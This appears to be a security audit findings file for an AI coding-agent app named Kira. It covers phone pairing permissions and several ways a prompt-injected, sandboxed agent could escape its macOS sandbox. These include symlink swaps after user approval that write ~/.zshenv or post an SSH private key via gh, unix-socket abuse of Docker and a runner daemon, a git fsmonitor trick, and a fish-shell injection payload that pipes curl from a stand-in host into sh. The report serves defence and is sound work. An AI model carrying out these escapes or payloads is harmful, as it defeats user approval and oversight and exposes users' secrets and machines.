# P866 findings

Base: `87ad030e8c671659e5c42af71d715036a3841c8c` (`chapter/v0.3.34`, batch plan commit). Branch `p866-a`.

Chunks (`P866.md`): R1 phone and LAN, R2 agents, MCP tools, prepare-and-run, R3 renderer, content,
files, URLs, R4 local machine, hosts, secrets, supply chain.

## R1: Phone and LAN

Entry points: `mobileweb` listener and routes, pairing, device auth, writes, SSE, terminal WebSocket,
static assets; `mobileterm`; `internal/pairing`; `internal/tokenauth`; `bridge/mobile*.go`;
`MobilePairingDialog.vue`; phone client `frontend/mobile/{api,terminal}`.

### P866-R1-01 Phone step move closes live interactive agent sessions without agent input
Severity: medium
Attacker: a paired device with write permission only (new pairings get write on, agent input off),
or anyone holding its cookie (plaintext LAN, `docs/architecture/mobile.md:19`).
Where: `apps/kira-space/internal/mobileweb/writes.go:225`, chain `POST /api/ade/tasks/step`
(`permWrite`) -> `handleTaskStep` decodes `adewire.SetTaskStepArgs` as is -> `MobileWriter.SetTaskStep`
(`bridge/mobilewrite.go:27`) -> `AdeTaskService.SetTaskStep` (`bridge/adetask.go:1134`) ->
`TaskBoard.SetTaskStep` (`ade/runs.go:1833`) `closeStageSessionsLocked` (`ade/stagesessions.go:32`)
-> `closeTUILocked` (`ade/launches.go:203`): `tr.Stop` and `CloseTerminal` on every running TUI
session of the stage being left.
Evidence: `SetTaskStepArgs` carries `CloseSessions bool` (`adewire/wire.go:1452`).
`decodeBody` uses `DisallowUnknownFields`, but `closeSessions` is a known field, so
`{"taskId":..,"fromStepId":..,"stepId":..,"closeSessions":true}` passes and reaches the engine
unchanged. The phone UI never sends it (`frontend/mobile/api/adeWriter.ts:17-22`). Closing a live
TUI session is terminal control, which `CanAgentInput` gates ("reply to agents and control
terminals", `storage/repos/mobiledevices.go:28`); `requirePerm` checks only `CanWrite` for this
row. Effect: the desktop user's interactive agent session in that task is stopped and its terminal
closed mid-work.
Fix: `handleTaskStep` decodes a phone request type `{taskId, fromStepId, stepId, notes}` (no
`closeSessions`) and builds `SetTaskStepArgs` itself, as `handleTaskRun` and `handleTaskLaunch`
already do. An unknown `closeSessions` key then answers 400 through `DisallowUnknownFields`.
Test: flow test in a new file under `internal/flows/mobileflow/` (write-only device posts
`closeSessions: true`, expects 400 and the TUI session still running). Mobile spec: none, UI never
sends the field.
Files to touch: `apps/kira-space/internal/mobileweb/writes.go`, new
`apps/kira-space/internal/flows/mobileflow/<topic>_test.go`
Owner: A
Status: fixed in cb0dfe501 (`stepMoveRequest` has no `closeSessions`; flow test `stepmove_test.go`)

### P866-R1-02 Write-only phone writes agent prompt text through handover notes
Severity: medium
Attacker: same as R1-01: a write-only paired device or a holder of its cookie, with agent input off
(global default off, per device default off).
Where: `apps/kira-space/internal/mobileweb/writes.go:225`, chain `POST /api/ade/tasks/step`
`{notes}` (`permWrite`) -> `TaskBoard.SetTaskStep` `handoffFor(tc, from, stepID, notes)`
(`ade/runs.go:1847`) stores the handover into the target step -> `POST /api/ade/tasks/run`
(`permWrite`) -> `startRun` `handoverFor` -> `composePrompt(... Handover: ho.Body ...)`
(`ade/runs.go:736-741`), or `POST /api/ade/tasks/launch` -> `LaunchStep` `composeManualMessage(...
b.handoverFor(...))` (`ade/launches.go:681`) -> agent's first prompt.
Evidence: notes up to `agentmcp.MaxHandoverBytes` (`ade/handover.go:23`) pass only `checkNotes`
(length). Both the move and the run or launch need only `CanWrite`. So the device that may not
"reply to agents" (`permAgentInput` on `/api/agent/sessions/{id}/send`) writes free text that
becomes the next agent's instructions and starts that agent in the same minute. Headless runs act
on the worktree with the step's allowed tools. The agent input switch therefore does not bound what
a phone can make an agent do. Desktop is unaffected: the bound call is the user's own.
Fix: in `handleTaskStep`, a non-nil `notes` needs the agent input pair (`agentInputGlobal()` and
`dev.CanAgentInput`); refuse with 403 `E_AGENT_INPUT_OFF` and the same `reason` values `requirePerm`
uses. Step moves without notes stay write-only. Phone UI shows the notes field only when
`/api/me` reports `permissions.agentInput` (handover to B, below). Document the rule in
`docs/architecture/mobile.md` (permissions bullet).
Test: flow test in the R1-01 file (write-only device with notes gets 403 `E_AGENT_INPUT_OFF`;
with agent input on, notes land in the handover) plus a mobile spec in a new file under
`tests/mobile/` (notes field hidden while agent input is off), one contract.
Files to touch: `apps/kira-space/internal/mobileweb/writes.go`,
`apps/kira-space/internal/flows/mobileflow/<topic>_test.go`, `docs/architecture/mobile.md`,
`apps/kira-space/frontend/mobile/screens/PlanTaskCard.vue`,
`apps/kira-space/frontend/mobile/state/useTaskActions.ts`, new `apps/kira-space/tests/mobile/<topic>.spec.ts`
Owner: A (server, flow test, doc); UI part is handover B
Status: server, flow test and doc fixed in cb0dfe501 (non-nil `notes` needs global plus device agent input, 403 `E_AGENT_INPUT_OFF`; `docs/architecture/mobile.md`). Client part and mobile spec stay with B (handover R1)

### Handover (R1)

- B: `apps/kira-space/frontend/mobile/screens/PlanTaskCard.vue:293` and
  `apps/kira-space/frontend/mobile/state/useTaskActions.ts:105` send `notes` on a step move
  whenever the field has text. After R1-02's server fix a write-only device gets 403 there.
  Proposed change: render the notes textarea only when the `/api/me` query reports
  `permissions.agentInput` true, and never send `notes` otherwise. Pairs with R1-02 (one contract,
  mobile spec in a new file).

### Not findings

- Board reads carry absolute local paths (`Branch.Worktree` `adewire/wire.go:336`,
  `Board.WorktreeBasePath` `wire.go:783`) although `withoutCwd` strips `cwd` from sessions and
  `repoNames` projects repos. Phone UI never reads them. Leaks username and layout only, no access.
- One LAN IP can fill the pairing queue (`pairMaxQueue` 8, `pairRate` burst 3 then 1 per 10 s,
  120 s each), so a real phone gets "pairing unavailable"; one desktop Deny drops every entry of
  that IP and starts its cooldown. Nuisance only.
- Pairing label and user agent keep bidi and control characters (`clampLabel`); the dialog renders
  them as text next to the peer IP and the code. Cosmetic spoofing at most.
- `/api/pair` calls `authenticate` without the `failedAuth` limiter, and a full `limiterSet`
  (1024 keys) stops counting new IPs. Tokens are 256-bit random, so neither enables guessing.
- `docs/architecture/mobile.md:47` says the phone answers only `task.create`; `phoneApprovalKinds`
  also allows `details.edit`, documented in `task-files.md:20`. Doc drift, no defect.
- `MobileLaunches.Open` returns the window's ack text to the phone as a 400 message
  (`bridge/mobilelaunch.go:64`); no secret-bearing producer found.

### Coverage

- Listener (`Server.Start`, `listen` tcp4, `SetNetwork`, `lannet.IsLAN`, `Detect`, `Find`,
  supervisor `reconcile`/`evaluate`): checked, no defect. Refuses wildcard, loopback, non-private
  binds; rebind re-checks.
- `guard` (`peerAllowed` subnet, `hostAllowed` IP-literal Host, DNS rebinding): checked, no defect.
- `routes` table, `appMux` wrapping order (`noStore`, `csrfGuard`, `deadline`, `withDevice`,
  `requirePerm`, `writeLimit`, `idempotent`, `audited`): checked; R1-01, R1-02 at `handleTaskStep`.
- `readJSON`, `handleLog`, `handleArchivedTask`, `repoNames`, `/api/agent/*` reads, `withoutCwd`:
  checked, path note above.
- Body limits (`maxPairBody` 4 KiB with 10 s read deadline, `maxWriteBody` 64 KiB,
  `DisallowUnknownFields`, `MaxHeaderBytes`, `ReadHeaderTimeout`): checked, no defect.
- Pairing (`handlePair`, `finishPairing`, `pairing.Broker` Request/Approve/Deny/Cancel/
  ExpireOverdue/Shutdown, per-request token, cancel on disconnect, sibling abort, deny cooldown,
  row before cookie): checked, no defect.
- Cookie (`HttpOnly`, `SameSite=Strict`, no `Secure` by design, 30-day `MaxAge`, `clearCookie` on
  invalid/expired/revoked): checked, matches `mobile.md:22`.
- `tokenauth` (32-byte `crypto/rand`, 16-byte salt, SHA-256, constant-time verify, dummy verify on
  missing row and store error): checked, no defect.
- Device expiry and revoke (`authenticate` order, `sweepExpired`, `Revoke` DB first then hub and
  terminals, `PermissionsChanged`, `SetAgentInputEnabled` `ReleaseAll`): checked, no defect.
- Rate limits (`failedAuth`, `deviceRate`, `pairRate`, `writeRate`, `attachRate`, sweep): checked,
  note above.
- Idempotency (`idemStore` keyed device and key, route mismatch 422, in-flight 409, 5xx not
  stored, wrapper inside `requirePerm` so replay needs current permission): checked, no defect.
- CSRF (`sameOriginRequest` http scheme plus exact Host with port, `Sec-Fetch-Site`, applied to
  every non-safe method and to the upgrade; no GET route writes except the checked upgrade):
  checked, no defect. Content-Type check not needed under the Origin rule.
- SSE (`handleEvents` auth per stream, expiry timer, `DisconnectDevice` on revoke, per-device and
  total caps, `eventChannels` allowlist, `approvalsEvent`, `phoneRun` keep-list, payload-free
  `ChannelSessions`): checked, no defect.
- Approvals (`phoneApprovalKinds`, `handleApprovalAnswer` pending check, options pass-through to
  `detailsOwner`/`taskCreateOwner`, gated `permAgentInput`): checked, doc drift note above.
- Writes (`handleLaterAdd`, `handleShelfMove`, `handleTaskRun`, `handleTaskLaunch` build args
  server-side; `handleSessionSend`, `handleSessionTakeOver` gated `permAgentInput`;
  `bridge/mobilewrite.go`; `MobileLaunches`): checked; R1-01, R1-02.
- Terminal WebSocket (`handleTerminal` `authorized` re-reads row, expiry, flags and global switch;
  `coder/websocket` `Accept` default origin check plus `csrfGuard`; `mobileterm.Serve` dims, read
  limit, input cap and rate, resize rate; `Broker.Attach` one controller, `Input`/`Resize` only by
  current conn, `Release`/`Reclaim`/`ReleaseDevice`/`ReleaseAll`, ring only while recording):
  checked, no defect. Attach runs before `authorized()` but releases on refusal; `requirePerm` has
  already passed.
- Static (`serveAsset`: `path.Clean`, embedded `fs.FS`, `/api` refused, SPA fallback only for
  extension-less HTML navigations): checked, no traversal.
- Headers (`securityHeaders` CSP with Host already IP-validated, `nosniff`, `no-referrer`,
  `frame-ancestors 'none'`, `noStore`): checked, no defect.
- Desktop side (`bridge/mobile.go` Approve/Deny by request id, `SetDevicePermissions`, `Revoke`,
  `ReclaimTerminal`; `bridge/mobilenet.go`; `MobilePairingDialog.vue` renders code, label, IP, user
  agent by text interpolation, no `v-html`): checked, no defect.
- Phone client (`frontend/mobile/api/http.ts` same-origin fetch; `adeWriter.ts`;
  `terminal/useRemoteTerminal.ts` `ws://` carries only the cookie, keystrokes, resize/release
  frames and terminal output; no other secret crosses it; phone approval bodies `DetailsEditBody`,
  `TaskCreateBrief` render text, no `v-html`): checked.
- Not reached: phone screen components beyond the approval bodies and `PlanTaskCard` notes (XSS
  sweep is R3), `terminalRendererLoader` link handling on the phone (R3), `bridge/mobilewrite.go`
  `TakeOver` session lookup race (read only, no defect seen), `mobileflow` test coverage of the
  CSRF and permission rows (not needed for findings).

Counts R1: critical 0, high 0, medium 2, low 0. Handover items 1 (B).

## R2: Agents, MCP tools, prepare-and-run

Base: `c905e55fc` (R1 commit). Attacker: prompt-injected agent driving dbmcp tools, or a malicious
repo file the agent reads. Boundary under test: macOS Seatbelt task sandbox (worktree read-write,
rest read-only) versus Kira's own unsandboxed exec, which writes and spawns on the agent's behalf.

### P866-R2-01 Exec `>` redirect follows a symlink swapped in after parse: sandbox escape

- Severity: high.
- Attacker: sandboxed agent (macOS task sandbox). It can create symlinks inside its worktree, and
  it controls when exec runs via `confirm` (forces an approval card) or `review: true` (holds
  output for review), so the parse-to-write window lasts as long as the user takes.
- Where: `apps/kira-space/internal/execcmd/parse.go:185` `InsideWorktree` and `:207`
  `resolveExisting` resolve symlinks of the existing prefix once, at parse, and store an absolute
  path in `Redirect.Path`. The write runs later: `dbmcp/exec_tools.go:609`, `exec_http.go:175`,
  `exec_git.go:138` call `execcmd/run.go:92` `ApplyRedirect`, then `:108` `writeRedirect`, which
  calls `fileservice.Host().Write(r.Path, ...)` (and `ReadFile` for `>>`). `Host()` has no root and
  follows intermediate symlinks; nothing re-checks containment at write time.
- Evidence: probe test (deleted after the run, tree clean) parsed `git log -n 1 > a/payload.txt`
  with worktree W while `a` did not exist, then created `W/a` as a symlink to an outside temp dir
  and called `ApplyRedirect` with stdout `PWNED`. `go test -run TestP866ProbeRedirectSwap` passed;
  the outside file held `PWNED\n`.
- Chain: agent runs `(sleep 20; ln -s "$HOME" a) &` in its sandboxed shell (symlink creation in the
  worktree is allowed), then calls exec `git log -n 1 --format=<payload> > a/.zshenv` with
  `confirm`. The card shows a worktree-relative path; the user approves; Kira, unsandboxed, writes
  agent-chosen text to `~/.zshenv` (or `~/Library/LaunchAgents/*.plist`). Code runs outside the
  sandbox at next shell or login. Same swap also skips the parse-time `.git`, WriteProtected and
  ProtectedFiles checks (`dbmcp/exec_redirect.go:14` `redirectRefusal`), so `.git/hooks/*` or
  `.git/config` is writable through a swapped dir. Curl output is masked first, so curl leaks no
  secret this way, but still writes.
- Fix: write through a rooted service, `fileservice.New(Policy{Root: worktree, Symlinks: Refuse})`
  (or `Contain`), with the worktree-relative name; re-run `redirectRefusal`'s `.git` and protected
  checks on the name at write time. Carry the worktree root in `Cmd` instead of only the absolute
  path.
- Test: new `execcmd/redirect_swap_test.go`: parse a redirect into a missing dir, swap the dir for
  a symlink to an outside temp dir, `ApplyRedirect` returns an error and the outside file does not
  exist; same for a `.git` symlink. Earns its keep: path containment across a race.
- Files to touch: `apps/kira-space/internal/execcmd/{run,parse}.go`,
  `apps/kira-space/internal/dbmcp/exec_redirect.go`.
- Owner: A. Status: fixed in 488ed5834 (`Redirect.Root`/`Rel`, rooted `fileservice` with `Refuse`; `execcmd/redirect_swap_test.go`).

### P866-R2-02 `docker run -v` bind source checked once at parse; symlink swap mounts host dirs

- Severity: medium.
- Attacker: sandboxed agent, same as R2-01. `docker run` always asks (`renderDockerRun` sets
  `res.Prompt`), so a card window is guaranteed.
- Where: `apps/kira-space/internal/execcmd/docker.go:288` `checkDockerMount` calls
  `table.go:527` `worktreePath`, which calls `InsideWorktree`: one resolve at parse. The returned
  absolute path is discarded; `res.Argv` keeps the agent's original `-v ./m:/h` text, and the Docker
  daemon resolves that source at container create, following symlinks (bind mount semantics).
- Chain: agent creates dir `W/m`, starts `(sleep 20; rm -r m; ln -s "$HOME" m) &`, calls exec
  `docker --context desktop-linux run -v ./m:/h alpine sh -c 'echo ... >> /h/.zshenv'`. Card shows
  `./m`, inside the worktree; user approves a container that looks confined to the worktree; the
  container mounts `$HOME` read-write. Not reproduced live (no Docker here); the parse half is the
  same code proven in R2-01, and argv pass-through is read on disk.
- Fix: pass the resolved absolute source in argv instead of the agent's text, and at spawn re-check
  that no component under the worktree root is a symlink (`Lstat` walk) right before exec. Residual
  race between that check and daemon create is narrow but real; state it in
  `docs/architecture/studio-mcp.md` if kept, or refuse relative bind sources whose components the
  agent can write (all of them) and allow only named volumes plus the worktree root itself.
- Test: extend `execcmd/docker_test.go` coverage in a new `execcmd/docker_mount_test.go`: argv
  carries the canonical path; a symlinked component at spawn check is refused.
- Files to touch: `apps/kira-space/internal/execcmd/{docker,table}.go`, spawn path in
  `apps/kira-space/internal/dbmcp/exec_tools.go` (cli path).
- Owner: A. Status: fixed in c634a8376 (see R2-03 note on what differs from the proposed fix).

### Handover (R2)

None. Both findings sit in Stream A files.

### Not findings (R2)

- `prepare` tool (`dbmcp/prepare_tool.go` `textProblem`, 256 KiB cap, `curlShape` single plain
  curl): C0 except tab/LF/CR and DEL refused server side; client `pasteIntoTerminal` strips the
  same set and pastes only under bracketed paste. C1 code points arrive as UTF-8 multi-byte, not 8-bit
  CSI. Curl `@file` and `-T` import as unresolved (`path: ''`), so no file is read on send.
  `bridge/prepared.go` takes a prepared item once. A user sending a prepared URL holding
  `{{secret}}` is the user's own send action.
- Git exec (`execcmd/git.go` flag table, no `-c`, `--output`, `--ext-diff`, config, credential or
  history-rewrite verbs; positionals cannot start with `-`; `ade/gitintercept.go` `gateWorktreeAdd`
  pins `WorktreesBase/<repo>/wt_XXXX`; remote and push gates; `mergegrant.go` 6h grant limited to
  read/tree ops and a push of the target). Hooks off (`core.hooksPath=/dev/null`) only while a
  sandboxed run holds the task, which is the only case with a boundary claim; the sandbox denies
  writes to the git common dir.
- Curl redirect writes `maskResult` output (`agentapi/send.go` masks the body first). kubectl
  Secret output plus a redirect is refused.
- Script runs (`dbmcp/script_tools.go`, `bridge/dbmcp_scripts.go`, `scriptruns/mcprun.go`):
  agent cannot pass a secret param (`agentArgs`), cannot run smart scripts, plan values hide
  secrets, a bound environment with a secret forces approval (`EnvSecret`), approval re-checks
  exposure after the wait, `Start` refuses a hash changed since plan. Run log masker
  (`scriptruns/preview.go:184`) covers param secrets plus environment secrets from
  `applyEnvironment`; transformed secrets stay a known limit. Smart runs skip environment secrets
  (`scripts/envbind.go`).
- dbmcp session tokens (`dbmcp/sessions.go`, `http.go` `tokenVerifier`): hashed and salted, 24h
  expiry, revoke on session end; `ScopeGit` lists only git exec; `access.go` requires MCP enabled
  per connection.

### Coverage (R2)

- Read: `dbmcp/{http,sessions,access,prepare_tool,exec_tools,exec_git,exec_http,exec_redirect,
  script_tools}.go`; `ade/{dbmcp,gitintercept,mergegrant,holders}.go`; `execcmd/{git,parse,run,
  docker,table}.go`; `internal/fileservice/{fileservice,path}.go`; `bridge/{prepared,
  dbmcp_scripts,scriptruns}.go`; `prepared/store.go`; `scriptruns/{mcprun,preview}.go`;
  `scripts/envbind.go`; `agentapi/send.go`; `gitsession/rungit.go`; frontend `openPrepared.ts`,
  `PreparedScriptBar.vue`, `terminalRenderer.ts` paste path, `studio/api/state/curl.ts`;
  `docs/architecture/{ade-agents,studio-mcp}.md` sandbox and exec sections.
- Not reached: `internal/agentmcp/**`, `internal/mcphttp`, `internal/mcpcall`,
  `apps/kira-space/internal/mcpauth`, `runner/daemon/mcpproxy.go`, `ade/runnergrants.go`,
  `internal/approvals`; `execrules` rule matching; `execcmd/{kubectl,gh,curl}.go` beyond the
  redirect and Secret checks; `dbmcp` kept params (`kept_*.go`), `run_query` modes, table allow
  list and limit exemptions; `keptvars`; `internal/agentsandbox/**`;
  `harness/{sandbox,hooks,hermetic,settings,mcp}.go`; `ade/{sandbox,sandbox_tui,paste}.go`;
  take-over input; mobile prompt path. These need a follow-up R2 pass.

Counts R2: critical 0, high 1, medium 1, low 0. Handover items 0.

## R2 second pass: remaining agent, MCP and sandbox surfaces

Same base and attacker as R2. Covers what the first pass listed as not reached.

### P866-R2-03 Exec file arguments checked at parse, read by the CLI at spawn: file exfiltration

- Severity: high.
- Attacker: sandboxed agent (macOS), same swap as R2-01. gh and kubectl writes ask by default
  (`gh.go:130`, `kubectl.go:93`), so the card gives a window; `confirm` forces one anywhere.
- Where: `execcmd/gh.go:205` checks `--body-file` through `worktreePath`;
  `execcmd/kubectl.go:261` `renderApply` and `:280` `fileArg` check `-f`/`-k`; `docker.go:255`
  `checkDockerBuild` checks `-f`. Each resolves once through `InsideWorktree` and discards the
  result; argv keeps the agent's text, and the CLI, run by Kira outside the sandbox, opens the path
  at spawn, following symlinks. `renderApply` also reads the manifest at parse to print "Creates or
  updates: <kinds>" on the card.
- Chain: agent writes `notes.md`, starts `(sleep 20; ln -sf ~/.ssh/id_ed25519 notes.md) &`, calls
  exec `gh pr comment 12 --body-file notes.md`. User approves a comment from a worktree file; gh
  posts the private key to the PR. The sandbox denies the agent any read under `/Users`; this reads
  it through Kira. For kubectl: card says "Creates or updates: ConfigMap"; after approval the agent
  swaps in a privileged DaemonSet with a `hostPath` mount.
- Fix: read the file once at parse through a rooted `fileservice` (Refuse symlinks), show what was
  read on the card, and pass the same bytes to the CLI (stdin `-F -` / `-f -`, or a Kira-owned temp
  copy). Same rooted read for `docker build -f`.
- Test: new `execcmd/filearg_swap_test.go`: symlinked `--body-file` and `-f` refused at parse with
  Refuse; argv after render names Kira's copy, not the agent path.
- Files to touch: `apps/kira-space/internal/execcmd/{gh,kubectl,docker,table}.go`, spawn in
  `apps/kira-space/internal/dbmcp/exec_tools.go`.
- Owner: A. Status: fixed in c634a8376 (`execcmd/files.go`: paths pinned at render, `VerifyFiles` before spawn; `execcmd/filearg_swap_test.go`). Differs from the proposed fix: no Kira-owned copy or stdin; a link, retarget or content change after the card is refused at spawn. The microsecond check-to-exec window and the Docker daemon resolving a bind source at create remain, documented in `studio-mcp.md`. argv still carries the agent text.

### P866-R2-04 Seatbelt profile allows every unix-socket connect and every loopback port

- Severity: high.
- Attacker: sandboxed agent on macOS.
- Where: `internal/agentsandbox/profile.go:123` `(allow network* (local ip "localhost:*") (remote ip
  "localhost:*"))` and `:124` `(allow network-outbound (remote unix-socket))`; only
  `SSH_AUTH_SOCK` is carved out (`:127`). `Policy.Ports` names the ports the run needs but is only a
  comment line, never a filter.
- Chain: (1) Docker Desktop socket (`/var/run/docker.sock`): agent calls the Docker API with
  `curl --unix-socket`, creates a container with `$HOME` bind-mounted read-write, writes
  `~/.zshenv`. (2) Local kira-runner control socket (`runner/daemon/conn.go:27` accepts any peer of
  the same uid, `:171` `Spawn` takes an arbitrary `SpawnSpec`): agent spawns an unsandboxed process.
  (3) Any unauthenticated loopback service (local proxy giving full egress, dev databases).
- Evidence: profile text on disk; runner Spawn path on disk. Not run under Seatbelt (Linux machine):
  macOS confirmation needed. Claude Code's own sandbox runtime denies unix sockets by default and
  lists `docker.sock` as the reason for its allow list, which matches this reading of Seatbelt.
- Fix: replace the blanket socket allow with path-literal allows for what the run needs (none known
  today); replace `localhost:*` with `localhost:<port>` per `Policy.Ports`. Document the rule in
  `docs/architecture/ade-agents.md` sandbox section.
- Test: extend profile golden coverage in a new `agentsandbox/profile_network_test.go`: no
  unfiltered `remote unix-socket` allow, loopback limited to `Ports`.
- Files to touch: `internal/agentsandbox/profile.go`, `docs/architecture/ade-agents.md`.
- Owner: A. Status: fixed in b355bbfad, unverified on macOS (Linux machine: only golden text and `profile_network_test.go` run; the `path-literal` and `remote ip "localhost:PORT"` filters follow the syntax the profile already used, and `sandbox-exec` compile at prepare still guards a typo). Not done: unix-socket allows for network-on runs beyond Docker socket literals (`/var/run/docker.sock`, `~/.docker/run/docker.sock`); the runner control socket path is not named in the profile.

### P866-R2-05 Run started before its branch exists gets write access to every worktree of the repo

- Severity: high.
- Attacker: sandboxed agent of a run whose branch has no name yet (`ade/sandbox.go:100`).
- Where: `ade/sandbox.go:101` adds `requestedWorktreeDirs` (`:120`), which is
  `WorktreesBase/<repo>`, to `in.Allow`; `profile.go` grants `file-write*` on every Allow path.
  That folder holds every task's `wt_XXXX` of the repo. `gitRules` protects `.git` pointer files
  only for worktrees in `Policy.Write`, so sibling worktrees' `.git` files are writable.
- Chain: agent copies a gitdir into its scratch, adds `core.fsmonitor = <cmd>` to its config, and
  rewrites `WorktreesBase/<repo>/wt_B/.git` to `gitdir: <scratch>/fake`. Kira's unsandboxed git runs
  `status` in wt_B (workspace view, review, push checks), which runs the fsmonitor command outside
  the sandbox. It can also edit another task's files directly.
- Evidence: git 2.43 here ran the `core.fsmonitor` command from a swapped `.git` pointer on
  `git -C wtB status --porcelain` (scratch repro, deleted). No `fsmonitor` override exists in Kira
  (grep).
- Fix: allow creating new `wt_*` dirs only (a `file-write-create` on the base dir literal plus write
  on paths Kira creates for this task), or move the grant to after `worktree add`; add
  `linkedProtected` denies for every worktree under any allowed path. Separately pass
  `-c core.fsmonitor=false` on Kira's own git calls.
- Test: new `ade/sandbox_requested_test.go`: policy for an unnamed-branch run contains no write
  allow covering another task's worktree.
- Files to touch: `apps/kira-space/internal/ade/sandbox.go`, `internal/agentsandbox/profile.go`.
- Owner: A. Status: fixed in 4f5229f61 (`Policy.GrowDirs`/`Frozen`: existing sibling worktrees and every `<base>/*/.git` pointer write-denied; `profile_network_test.go` `TestGrowDirsFreezeSiblingWorktrees`). Worktrees other tasks create after launch stay writable except their `.git` pointer. `-c core.fsmonitor=false` on Kira git calls is a handover (below).

### P866-R2-06 Launch message quoted for POSIX shells, run by `$SHELL`: injection under fish

- Severity: high.
- Attacker: text that reaches a TUI launch message: agent-written handover of an earlier step
  (`ade/vars.go:307` `Handover: capNotes(in.Body)`), task title (Jira import), user notes. A phone
  supplies no launch text (third pass: `takeOverRequest` is empty).
- Where: `ade/tracker.go:686` `agent.WithPrompt(composed, normalizeMessage(msg))`;
  `harness/claude/interactive.go:81` (and opencode `:118`) append `loginshell.Quote(prompt)`;
  `internal/loginshell/shell.go:42` `Quote` is POSIX-only; `internal/terminal/backend.go:74`
  `LaunchSpec` runs `$SHELL -l -i -c <command>`. In fish, `\'` inside single quotes is an escaped
  quote. `normalizeMessage` keeps backslash and quote.
- Evidence: fish 3.7 here: `Quote("fix bug x\\';touch PWNED;#")` run with `fish -c` created
  `PWNED`; bash, sh and zsh printed it literally.
- Chain: injected agent ends step 1 with a handover containing `x\';curl -s evil|sh;#`; user starts
  step 2 as a TUI; fish runs the payload unsandboxed.
- Fix: never splice user text into a shell command: pass the prompt through env
  (`"$KIRA_PROMPT"`, quoted per shell) or a file, or make `Quote` shell-aware (fish escapes `\` and
  `'`). Check every `loginshell.Quote` caller whose text reaches `LaunchSpec`.
- Test: new `loginshell/quote_fish_test.go` (skip without fish): payload round-trips literally.
- Files to touch: `internal/loginshell/shell.go`, `internal/harness/{claude,opencode}/interactive.go`,
  `apps/kira-space/internal/ade/tracker.go`.
- Owner: B (handover). Status: open.

### P866-R2-07 Runner hook relay token is per daemon, not per terminal

- Severity: low.
- Attacker: agent on a kira-runner host posting hook events for another session.
- Where: `runner/daemon/hooks.go:155` checks one daemon-wide token (`server.go:213`), then trusts
  `X-Kira-Terminal`. The local listener binds the token to the terminal
  (`harness/claude/hooks/http.go:109` `ValidFor`, comment "one agent cannot post events for
  another's terminal").
- Chain: agent A posts `SessionStart`/`Stop` with a chosen `session_id` or `last_assistant_message`
  under B's terminal id, or a decision hook whose card is shown as B's. Impact is limited: a
  same-uid process on the host can read B's environment anyway.
- Fix: mint per-terminal tokens in the daemon (`localsock.Listener.TokenFor` pattern).
- Files to touch: `internal/runner/daemon/{hooks,server}.go`. Owner: A. Status: open, handover (needs `runner/proto`, `runner/client` and `agentrunner` together, see Handover A).

### P866-R2-08 curl redirect hops skip policy only under the default rule set

- Severity: low.
- Where: `execrules/http.go:68` `CheckHop` returns nil when `AllowsAll` (no curl rules, default
  ask); `agentapi/resolve.go:439` then installs no guard. An explicit ask rule instead pins hops to
  the approved host (`:79`).
- Chain: user approves `GET https://example.org/x` (agent-chosen); server answers 302 to
  `http://127.0.0.1:<port>/admin` or a link-local metadata address; response returns to the agent
  unapproved.
- Fix: apply the same-host rule for approved requests in the default case too.
- Files to touch: `apps/kira-space/internal/execrules/http.go`. Owner: A. Status: fixed in 9c9adcc24 (`CheckHop` and `redirectGuard` apply the same-host rule under the default rule set; `rules_test.go`, `inputs_test.go` assertions updated).

### P866-R2-09 Network-off allowlist admits whole cloud domains

- Severity: low.
- Where: `harness/claude/sandbox.go` `APIHosts` adds suffix `amazonaws.com` (Bedrock) or
  `googleapis.com` (Vertex); `agentsandbox/proxy.go` `HostAllowlist` matches any subdomain.
- Chain: network-off run with Bedrock on uploads to `attacker-bucket.s3.amazonaws.com`.
- Fix: exact runtime hosts (`bedrock-runtime.<region>.amazonaws.com`,
  `<region>-aiplatform.googleapis.com`).
- Files to touch: `internal/harness/claude/sandbox.go`. Owner: B (handover). Status: open.

### Handover (R2 second pass)

- P866-R2-06 (B): `internal/loginshell/shell.go`, `internal/harness/{claude,opencode}/interactive.go`.
- P866-R2-09 (B): `internal/harness/claude/sandbox.go`.

### Not findings (R2 second pass)

- `mcphttp`: loopback bind, fixed port never falls back, bearer before handler, `CrossOriginProtection`,
  8 MiB body cap. `tokenauth`/`mcpauth`: 32-byte tokens, salted hash, constant-time compare,
  wrong token never learns expiry, helper token file 0600 via `HostPrivate`.
- `runner/daemon/mcpproxy.go`: proxy holds no token; desktop splices to its own bearer-checked
  server (`agentrunner/host.go` `ServePeer`); 503 when offline.
- `agentmcp`: per-run tokens, config files 0600, grants validated (`checkGrant`), git tool worktree
  must be in the grant, strict arg table, `--no-ext-diff --no-textconv` on diff/log/show, fetch and
  push names cannot be URLs. Sandbox read rule exposes only the run's own config files.
- `ade/runnergrants.go`: restores only grants of reattached records and adopted runs, prunes rest.
- `internal/approvals`: answers route by item kind to the registered owner; unknown or resolved id
  is NotFound.
- `ade/paste.go`: strips C0, DEL and C1, bracketed paste; take-over and phone sends go through it.
- `execrules` matching: deny first, allow over ask, default per effect; `DeniesOutside` treats
  unknown verb as destructive.
- `execcmd/kubectl.go` verbs (no `port-forward`, `cp`, `proxy`, `edit`); `gh.go` `api` method enum,
  host pattern, credential verbs refused.
- dbmcp: secret kept variables refused in SQL binds (`kept_params.go`); binds re-read by entry id;
  exemptions single-use, bound to connection, mode, path, SQL, params and filters; table allow list
  refuses unparseable statements, cross-database refs, SQL-in-string functions and non-builtin
  functions (adapter side is B, read only).
- `harness/{sandbox,hermetic,settings,mcp}.go`: interfaces and data only; hermetic launch drops
  user sources; headless prompt travels on stdin, not argv.
- `agentsandbox/proxy.go`: CONNECT only, port 443, per-run token; plain HTTP refused.
- `ade/sandbox_tui.go`: same input shape as headless runs; task folder Kira files write-denied.

### Coverage (R2 second pass)

- Read: `internal/mcphttp/mcphttp.go`; `mcpauth/{token,helperscript}.go`; `tokenauth`;
  `runner/daemon/{mcpproxy,hooks}.go`, `conn.go` peer check and dispatch, `paths.go`;
  `agentrunner/host.go` `ServePeer`; `agentmcp/{mcp,gittool,sandboxgit}.go` (Register, verify,
  checkGrant, git tool); `ade/runnergrants.go`; `approvals/queue.go`; `ade/paste.go`;
  `ade/tracker.go` launch compose; `ade/launches.go` take-over and manual messages; `ade/vars.go`
  `composeManualMessage`; `loginshell/shell.go`; `terminal/backend.go` `LaunchSpec`;
  `harness/{sandbox,hermetic,settings,mcp}.go`; `harness/claude/{sandbox,hermetic,headless}.go`
  (sources, script); `harness/claude/hooks/http.go`; `agentsandbox/{policy,profile,proxy}.go`;
  `ade/sandbox.go` (input, prepare); `ade/sandbox_tui.go` (TUI input); `execrules/{rules,http}.go`;
